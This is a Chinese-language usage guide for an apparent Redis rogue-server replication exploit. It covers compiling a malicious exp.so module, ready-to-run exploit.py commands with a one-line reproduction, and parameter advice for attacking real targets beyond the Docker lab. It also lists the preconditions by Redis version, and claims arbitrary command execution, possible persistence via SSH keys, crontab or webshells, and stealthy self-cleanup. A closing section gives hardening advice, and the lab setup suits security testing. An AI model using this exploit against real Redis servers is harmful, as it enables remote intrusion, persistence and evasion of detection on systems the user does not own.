# 使用说明（用法 / 条件 / 效果）

## 一、如何使用

### 1. 准备环境

```bash
# 启动本地 Redis 主从复制测试环境 (Docker)
bash scripts/start.sh
# 验证主从复制正常
bash scripts/verify.sh
```

### 2. 编译恶意模块

```bash
cd modules && make
# 生成 modules/exp.so (ELF x86-64)
```

### 3. 运行利用

```bash
python3 src/exploit.py \
  --rhost 127.0.0.1 \
  --rport 6380 \
  --lhost 172.19.0.1 \
  --lbind 0.0.0.0 \
  --lport 21000 \
  --target-dir /tmp \
  --cmd id
```

参数说明：

| 参数 | 说明 |
|---|---|
| `--rhost/--rport` | 目标 Redis 地址端口（本环境映射到宿主机 6380） |
| `--lhost` | **目标视角**下攻击者 IP。容器环境 = docker 网关（`docker network inspect redis_redisnet` 看 Gateway，通常 172.19.0.1） |
| `--lbind` | rogue server 实际绑定地址，默认 0.0.0.0 |
| `--lport` | rogue server 端口，默认 21000 |
| `--target-dir` | 目标落盘目录，需 redis 进程可写（本环境用 /tmp 或 /data） |
| `--cmd` | RCE 要执行的命令，默认 id |
| `--auth` | 目标有密码时提供 |
| `--so` | 恶意模块路径，默认 modules/exp.so |

> 真实目标（非本 Docker 环境）时：`--lhost` 填攻击者真实可达 IP，`--target-dir` 填目标 redis 可写目录（常见 /tmp、/var/lib/redis、/proc/.../cwd）。

### 4. 端到端复现（复制即用）

```bash
# 一键复现
bash scripts/start.sh && (cd modules && make) && \
python3 src/exploit.py --rhost 127.0.0.1 --rport 6380 \
  --lhost 172.19.0.1 --lbind 0.0.0.0 --lport 21000 \
  --target-dir /tmp --cmd id
```

### 5. 清理

```bash
bash scripts/stop.sh        # 停止容器
```
（exploit.py 自身会在每次运行末尾自动卸载模块、删除落盘 .so、恢复 dir/dbfilename。）

## 二、使用的前置条件

利用能否成功，**全部取决于目标的暴露程度**：

1. **网络可达**
   - 攻击者能正向 TCP 连接目标 Redis 端口；
   - **目标 Redis 进程能反向 TCP 连接攻击者 rogue server 端口**（最关键、最易被防火墙拦死）。
2. **认证**
   - 无密码，或攻击者已知 `requirepass` / 持有可执行 `CONFIG`/`SLAVEOF`/`MODULE` 的 ACL 权限。
   - `protected-mode` 若开启但配了密码，带密码仍可利用。
3. **命令可用**
   - `CONFIG SET`（控 `dir`/`dbfilename`）、`SLAVEOF`/`REPLICAOF`、`MODULE LOAD`/`UNLOAD` 未被 `rename-command` 禁用。
   - Redis 7.0+ 需 `enable-module-command yes` 且 `enable-protected-configs yes`（默认都是 no → 默认不可利用）。
4. **版本**
   - Redis 4.0+（`MODULE LOAD` 引入版本）。4.x/5.x 默认配置可利用；6.x 视加固情况；7.0+ 默认安全。
5. **文件系统**
   - 存在 redis 进程可写、且 `MODULE LOAD` 能加载的目录（/tmp、/var/lib/redis 等）。
6. **RCE 权限 = Redis 进程权限**
   - redis 以 root 跑 → 危害最大；以低权 redis 用户跑 → 仍是该用户的 RCE。

## 三、达成什么效果

- **任意命令执行（RCE）**：以 Redis 进程权限在目标主机执行任意系统命令，并通过 `system.exec` 取回 stdout。
- **持久化（如需）**：可写 SSH 公钥、crontab、webshell 等（本工具聚焦模块加载链的 RCE，未实现写文件链，但原理上同源）。
- **本环境实测效果**：`system.exec id` → `uid=999(redis) gid=999(redis) groups=999(redis)`，证明已获取目标容器内 redis 用户权限的命令执行。
- **隐蔽性**：exploit 自动清理（卸载模块、删 .so、恢复配置），运行后目标无残留异常。

## 四、防御建议（对照）

- `bind 127.0.0.1`、强密码、ACL 收敛 `@dangerous` 权限；
- 7.0+ 保持 `enable-module-command no` + `enable-protected-configs no`；
- 低版本 `rename-command` 禁用 `CONFIG`/`MODULE`/`SLAVEOF`；
- 不以 root 运行 Redis，限制可写目录；
- 监控 `SLAVEOF`/`CONFIG SET dir`/`MODULE LOAD` 与 Redis 异常出站连接。

详细原理见 [docs/01-research.md](01-research.md)，实测记录见 [docs/04-test-log.md](04-test-log.md)。
